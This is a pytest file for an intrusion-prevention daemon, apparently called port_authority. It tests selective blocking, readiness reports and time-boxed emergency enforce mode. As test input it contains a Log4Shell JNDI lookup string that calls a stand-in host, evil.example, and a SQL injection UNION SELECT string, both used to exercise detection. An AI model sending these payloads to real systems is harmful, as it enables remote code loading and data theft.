"""Selective mode, the readiness prompt and time-boxed emergency enforce."""
import pytest

from port_authority.automode import ModeGovernor
from port_authority.bus import EventBus
from port_authority.config import AutomodeConfig, Config, ConfigError, CorrelationConfig, ProxyConfig, ShieldsConfig
from port_authority.correlate import Correlator
from port_authority.daemon import Daemon
from port_authority.engine.pipeline import Observation, Pipeline
from port_authority.lists import ListManager
from port_authority.proxyhook import ProxyHook
from port_authority.shields import effective_mode
from port_authority.store import EventStore

from .conftest import FakeRunner, http
from .test_advanced_detection import ev

LOG4SHELL = "/?x=${jndi:ldap://evil.example/a}"   # PA-5001, the rule's own score is 98
SQLI = "/p?id=1 UNION SELECT pass FROM u"          # a 90-point rule: blocks in enforce mode, not certain enough here


def packet(path, src):
    return Observation(sensor="nfqueue", src_ip=src, dst_port=8080, payload=http(path).encode())


@pytest.fixture
def setup(cfg, lists):
    store = EventStore(":memory:")
    mode = {"value": "selective"}
    return Pipeline.build(cfg, lists, store=store, mode_getter=lambda: mode["value"]), lists, store, mode, cfg


# ----------------------------------------------------------------------------- configuration
def test_config_defaults_and_validation():
    c = Config()
    assert c.automode.readiness and not c.automode.emergency and c.automode.selective_min_score == 95
    assert c.automode.emergency_severities == ["critical"] and c.automode.emergency_duration == 3600
    assert Config(general={"mode": "selective"}).general.mode == "selective"
    for bad in ({"readiness_after": "10m"}, {"emergency_duration": "30d"}, {"emergency_duration": "5s"},
                {"selective_min_score": 10}, {"emergency_severities": ["low"]}, {"emergency_severities": []},
                {"selective_rules": []}, {"emergency_max_per_day": 0}):
        with pytest.raises(ConfigError):
            AutomodeConfig(**bad)
    with pytest.raises(ConfigError):
        Config(general={"mode": "aggressive"})


# ----------------------------------------------------------------------------- 2. selective mode
def test_selective_blocks_exact_signatures_only(setup):
    pipeline, lists, store, mode, _ = setup
    d = pipeline.evaluate(packet(LOG4SHELL, "203.0.113.20"))
    assert d.action == "drop" and d.banned and d.enforced and lists.is_banned("203.0.113.20")
    d = pipeline.evaluate(packet(SQLI, "203.0.113.21"))
    assert d.action == "accept" and d.would_block and not d.enforced and not lists.is_banned("203.0.113.21")
    actions = {e["src_ip"]: e["action"] for e in store.list_events()}
    assert actions == {"203.0.113.20": "dropped+banned", "203.0.113.21": "would-block"}
    mode["value"] = "monitor"
    assert pipeline.evaluate(packet(LOG4SHELL, "203.0.113.22")).action == "accept"
    mode["value"] = "enforce"
    assert pipeline.evaluate(packet(SQLI, "203.0.113.23")).action == "drop"


def test_selective_match_respects_score_prefixes_and_ignores_imported_rules(setup):
    pipeline, _, _, _, cfg = setup
    m = pipeline.selective_match
    assert m(["rule PA-5001 Log4Shell JNDI lookup (98)", "model p=0.99"])
    assert m(["rule VP-3 virtual patch for CVE-2026-1 (95)"]) and m(["rule LOCAL-0001 my rule (100)"])
    assert not m(["rule PA-1001 SQL injection: UNION SELECT (90)"])           # below 95
    assert not m(["rule ET-2034567 ET EXPLOIT something (100)"])              # imported rule sets are not trusted here
    assert not m(["rule CRS-942100 SQLi (90, in ARGS:id)", "CRS anomaly score 10 (threshold 5)"])
    assert not m(["model p=0.99"]) and not m(["sshd brute force: 9 failed logins"]) and not m([])
    cfg.automode.selective_min_score = 90
    cfg.automode.selective_rules = ["PA-1"]
    assert m(["rule PA-1001 SQL injection: UNION SELECT (90)"]) and not m(["rule PA-5001 Log4Shell JNDI lookup (98)"])


def test_selective_never_acts_on_scores_without_a_signature(setup):
    pipeline, lists, _, _, _ = setup
    obs = Observation(sensor="authlog", src_ip="203.0.113.30", dst_port=22, proto="tcp")
    d = pipeline.report(obs, 95, ["sshd brute force: 12 failed logins"])
    assert d.would_block and not d.banned and not lists.is_banned("203.0.113.30")


def test_proxy_hook_in_selective_mode(tmp_path, cfg, lists):
    pipeline = Pipeline.build(cfg, lists, mode_getter=lambda: "selective")
    hook = ProxyHook(lambda: ProxyConfig(enabled=True, listen="127.0.0.1:0", challenges=False),
                     pipeline_getter=lambda: pipeline, lists=lists, mode_getter=lambda: "selective",
                     state_dir=str(tmp_path))
    hdrs = {"Host": "shop.example", "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Chrome/120.0 Safari/537.36",
            "Accept": "text/html", "Accept-Language": "en-US,en", "Accept-Encoding": "gzip, br"}
    assert hook.decide("198.51.100.5", "GET", LOG4SHELL, hdrs, b"", {})[0] == "block"
    assert hook.decide("198.51.100.6", "GET", "/p?id=1%20UNION%20SELECT%20pass%20FROM%20u", hdrs, b"", {})[0] == "allow"
    lists.add("deny", "198.51.100.7")
    assert hook.decide("198.51.100.7", "GET", "/", hdrs, b"", {})[0] == "block"   # your deny list always counts
    monitor = ProxyHook(lambda: ProxyConfig(enabled=True, listen="127.0.0.1:0"), pipeline_getter=lambda: pipeline,
                        lists=lists, mode_getter=lambda: "monitor", state_dir=str(tmp_path))
    assert monitor.decide("198.51.100.7", "GET", "/", hdrs, b"", {})[0] == "allow"


def test_shields_block_in_selective_mode():
    assert effective_mode(ShieldsConfig(), "CVE-2026-46300", "selective") == "block"
    assert effective_mode(ShieldsConfig(count_only=["CVE-2026-46300"]), "CVE-2026-46300", "selective") == "count"


# ----------------------------------------------------------------------------- governor
def governor(store=None, mode="monitor", **automode):
    cfg = Config(automode=automode)
    state = {"mode": mode, "now": 1_000_000.0, "changes": 0, "alerts": [], "saves": 0, "runtime": {}}

    def changed():
        state["changes"] += 1
    g = ModeGovernor(lambda: cfg, store or EventStore(":memory:"), state["runtime"],
                     lambda: state.__setitem__("saves", state["saves"] + 1), lambda: state["mode"], changed,
                     publish=lambda topic, p: state["alerts"].append(p),
                     selective_match=lambda reasons: any("(98)" in r for r in reasons), clock=lambda: state["now"])
    return g, state, cfg


def would_block(store, ts, ip, reason, label=None, action="would-block"):
    eid = store.add_event(ts=ts, sensor="nfqueue", src_ip=ip, score=92, action=action, reasons=[reason], dst_port=80)
    if label:
        store.set_label(eid, label)


# ----------------------------------------------------------------------------- 1. readiness
def test_readiness_report_verdicts():
    store = EventStore(":memory:")
    g, st, cfg = governor(store)
    assert st["runtime"]["mode_since"] == st["now"] and st["saves"] == 1
    r = g.readiness_report()
    assert r["verdict"] == "too early" and r["why"] == "0.0 of 7 days in monitor mode" and r["would_block"] == 0
    st["now"] += 8 * 86400
    for i in range(5):
        would_block(store, st["now"] - 3600, f"203.0.113.{i % 2}", "rule PA-1001 SQL injection: UNION SELECT (90)")
    would_block(store, st["now"] - 3600, "203.0.113.9", "rule PA-5001 Log4Shell JNDI lookup (98)", label="tp")
    would_block(store, st["now"] - 3600, "203.0.113.9", "rule PA-5001 Log4Shell JNDI lookup (98)", action="dropped+banned")
    would_block(store, st["now"] - 30 * 86400, "203.0.113.99", "from before this mode began (90)")
    r = g.readiness_report()
    assert r["verdict"] == "ready" and r["would_block"] == 6 and r["sources"] == 3 and r["confirmed"] == 1
    assert r["unreviewed"] == 5 and r["selective_would_block"] == 1 and r["false_positives"] == 0
    assert r["top_reasons"][0] == ("PA-1001 SQL injection: UNION SELECT", 5)
    assert any("mode selective" in s and "1 of these 6" in s for s in r["next_steps"])
    assert r["next_steps"][-1] == "full protection: port-authority mode enforce"
    would_block(store, st["now"] - 60, "198.51.100.1", "rule PA-1001 SQL injection: UNION SELECT (90)", label="fp")
    r = g.readiness_report()
    assert r["verdict"] == "not ready" and "1 of the 7 would-be blocks were marked as false positives" in r["why"]
    assert r["false_positive_reasons"] == [("PA-1001 SQL injection: UNION SELECT", 1)]
    cfg.automode.readiness_max_false_positives = 1
    assert g.readiness_report()["verdict"] == "ready"
    st["mode"] = "selective"
    assert not any("mode selective" in s for s in g.readiness_report()["next_steps"])
    st["mode"] = "enforce"
    assert g.readiness_report()["verdict"] == "enforcing"


def test_readiness_prompt_fires_once_per_repeat_and_resets_on_mode_change():
    g, st, cfg = governor()
    g.tick()
    assert st["alerts"] == []                     # too early: stay quiet
    st["now"] += 7 * 86400 + 1
    g.tick()
    g.tick()
    assert len(st["alerts"]) == 1 and st["alerts"][0]["kind"] == "mode"
    assert st["alerts"][0]["title"] == "Enforce-mode readiness: ready" and "port-authority readiness" in st["alerts"][0]["body"]
    assert st["changes"] == 0                     # it only suggests: the mode is never changed
    st["now"] += 7 * 86400 + 1
    g.tick()
    assert len(st["alerts"]) == 2
    g.mode_set_by_admin()                         # the clock restarts with every explicit mode change
    st["now"] += 86400
    g.tick()
    assert len(st["alerts"]) == 2
    cfg.automode.readiness = False
    st["now"] += 30 * 86400
    g.tick()
    assert len(st["alerts"]) == 2
    quiet, st2, _ = governor(mode="enforce")
    st2["now"] += 30 * 86400
    quiet.tick()
    assert st2["alerts"] == []


# ----------------------------------------------------------------------------- 3. emergency enforce
CRITICAL = {"id": 7, "severity": "critical", "key": "203.0.113.5", "chain": "exploit → post_exploit"}


def test_emergency_is_off_by_default_and_needs_the_right_severity():
    g, st, _ = governor()
    g.on_incident("incident", CRITICAL)
    assert g.emergency() is None and st["changes"] == 0 and st["alerts"] == []
    g, st, _ = governor(emergency=True)
    g.on_incident("incident", {**CRITICAL, "severity": "high"})
    assert g.emergency() is None
    g, st, _ = governor(emergency=True, mode="enforce")
    g.on_incident("incident", CRITICAL)
    assert g.emergency() is None                  # already enforcing: nothing to do


def test_emergency_is_time_boxed_alerts_and_reverts():
    store = EventStore(":memory:")
    g, st, _ = governor(store, emergency=True, emergency_duration="30m")
    g.on_incident("incident", CRITICAL)
    em = g.emergency()
    assert em["until"] == st["now"] + 1800 and em["incident"] == 7 and em["previous"] == "monitor"
    assert "critical incident #7 (203.0.113.5)" in em["reason"] and st["changes"] == 1
    assert st["alerts"][0]["title"] == "EMERGENCY enforce mode for 30 min: incident #7" and st["alerts"][0]["score"] == 100
    g.on_incident("incident", {**CRITICAL, "id": 8})      # a second incident does not extend it
    assert g.emergency()["until"] == em["until"] and st["changes"] == 1
    st["now"] += 1700
    g.tick()
    assert g.emergency() is not None
    st["now"] += 200
    g.tick()
    assert g.emergency() is None and "emergency" not in st["runtime"] and st["changes"] == 2
    assert st["alerts"][-1]["title"] == "Emergency enforce ended: back to monitor mode"
    audit = [a["command"] for a in store.list_audit(limit=10)]
    assert set(audit) == {"mode.emergency", "mode.emergency_end"}


def test_emergency_daily_limit_and_admin_override():
    g, st, _ = governor(emergency=True, emergency_duration="10m", emergency_max_per_day=2)
    for i in range(3):
        g.on_incident("incident", {**CRITICAL, "id": i})
        st["now"] += 700
        g.tick()
    assert st["changes"] == 4 and len(st["runtime"]["emergency_log"]) == 2   # third one refused
    st["now"] += 86400
    g.on_incident("incident", CRITICAL)
    assert g.emergency() is not None
    ended = g.mode_set_by_admin()                 # any explicit mode command ends it at once
    assert ended["incident"] == 7 and g.emergency() is None


# ----------------------------------------------------------------------------- correlator publishes incidents
def test_correlator_publishes_incident_events():
    bus = EventBus()
    seen = []
    bus.subscribe("incident", lambda t, p: seen.append(p))
    c = Correlator(CorrelationConfig(), EventStore(":memory:"), ListManager(), bus, mode_getter=lambda: "monitor")
    c.on_event(ev(1, "203.0.113.5", 95, ["honeypot: telnet"], sensor="honeypot", ts=900))
    c.on_event(ev(2, "203.0.113.5", 98, ["rule PA-5001 Log4Shell JNDI lookup (98)"], ts=1000))
    c.on_event(ev(3, "local", 95, ["post-exploitation: service java[9] started /usr/bin/curl"], sensor="runtime",
                  direction="local", ts=1030, process="curl[77]"))
    assert [p["severity"] for p in seen] == ["high", "critical"]
    assert seen[-1]["key"] == "203.0.113.5" and seen[-1]["stages"] == ["recon", "exploit", "post_exploit"]


# ----------------------------------------------------------------------------- daemon
USERS = {0: ("root", []), 1000: ("alice", ["port-authority-admin"]), 1001: ("bob", ["port-authority"])}


@pytest.fixture
def daemon(tmp_path):
    cfg = tmp_path / "config.toml"
    cfg.write_text(f"""
[general]
state_dir = "{tmp_path / 'state'}"
mode = "monitor"
[engine]
custom_rules_dir = ""
[automode]
emergency = true
emergency_duration = "20m"
""")

    def make():
        d = Daemon(str(cfg), str(tmp_path / "secrets.toml"), socket_path=str(tmp_path / "pa.sock"), runner=FakeRunner(),
                   require_root=False, enable_sensors=False, enable_network=False,
                   group_lookup=lambda u, g: USERS.get(u, ("x", [])))
        d.setup()
        return d
    d = make()
    d.remake = make
    yield d
    d.shutdown()


def call(d, uid, cmd, **args):
    return d.dispatch(d.authorizer.identify(uid, uid), cmd, args)


DROP = 'exthdr frag exists counter drop comment "pa-shield-frag"'


def test_daemon_selective_mode(daemon):
    assert not call(daemon, 1001, "mode.set", mode="selective")["ok"]      # viewers cannot change the mode
    assert call(daemon, 1000, "mode.set", mode="selective")["result"]["mode"] == "selective"
    assert DROP in daemon.runner.scripts[-1]                               # the shields block in selective mode
    r = call(daemon, 1001, "analyze", text=http(LOG4SHELL))["result"]
    assert r["score"] >= 95
    d = daemon.pipeline.evaluate(packet(LOG4SHELL, "203.0.113.40"))
    assert d.action == "drop" and daemon.lists.is_banned("203.0.113.40")
    assert daemon.pipeline.evaluate(packet(SQLI, "203.0.113.41")).action == "accept"
    assert not call(daemon, 1000, "mode.set", mode="aggressive")["ok"]


def test_daemon_emergency_enforce_and_revert(daemon):
    assert daemon.mode() == "monitor" and not any(DROP in s for s in daemon.runner.scripts)
    # a real chain through the correlator: exploit, then post-exploitation on the host
    daemon.correlator.on_event(ev(1, "203.0.113.5", 98, ["rule PA-5001 Log4Shell JNDI lookup (98)"], ts=1000))
    assert daemon.mode() == "monitor"                                      # a single request never triggers it
    daemon.correlator.on_event(ev(2, "local", 95, ["post-exploitation: service java[9] started /usr/bin/curl"],
                                  sensor="runtime", direction="local", ts=1030, process="curl[77]"))
    assert daemon.mode() == "enforce" and daemon.base_mode() == "monitor"
    assert daemon.lists.is_banned("203.0.113.5")                           # the linked attacker is banned at once
    assert any(DROP in s for s in daemon.runner.scripts)                   # firewall re-applied for enforce mode
    got = call(daemon, 1001, "mode.get")["result"]
    assert got["mode"] == "enforce" and got["source"].startswith("emergency enforce, ") and "back to monitor" in got["source"]
    assert call(daemon, 1001, "status")["result"]["protect"]["automode"]["emergency"]["previous"] == "monitor"
    # survives a restart (persisted), then expires
    daemon.shutdown()
    again = daemon.remake()
    try:
        assert again.mode() == "enforce"
        again.runtime["emergency"]["until"] = 1.0
        again.governor.tick()
        assert again.mode() == "monitor" and DROP not in again.runner.scripts[-1]
        assert "emergency" not in again.runtime
    finally:
        again.shutdown()


def test_daemon_admin_ends_emergency_and_readiness_command(daemon):
    daemon.bus.publish("incident", CRITICAL)
    assert daemon.mode() == "enforce"
    assert call(daemon, 1000, "mode.set", mode="monitor")["result"] == {"mode": "monitor",
                                                                        "source": "runtime (port-authority mode)"}
    assert daemon.mode() == "monitor" and "emergency" not in daemon.runtime
    daemon.pipeline.evaluate(packet(SQLI, "203.0.113.50"))
    rep = call(daemon, 1001, "mode.readiness")["result"]
    assert rep["verdict"] == "too early" and rep["would_block"] == 1 and rep["emergency_enabled"]
    from port_authority import cli_protect as c
    from port_authority.cli import build_parser
    text = c.render_readiness(rep)
    assert text.startswith("TOO EARLY: 0.0 of 7 days in monitor mode") and "would have blocked 1 requests" in text
    assert "PA-1" in text and "203.0.113.50 (1)" in text
    assert build_parser().parse_args(["mode", "selective"]).mode == "selective"
    assert build_parser().parse_args(["readiness"]).func
    line = c.render_protect_status({"automode": {"emergency": {"until": 2e9, "reason": "critical incident #7",
                                                               "previous": "monitor"}}})
    assert line and line[0].startswith("  EMERGENCY   enforce mode until") and "port-authority mode monitor" in line[0]
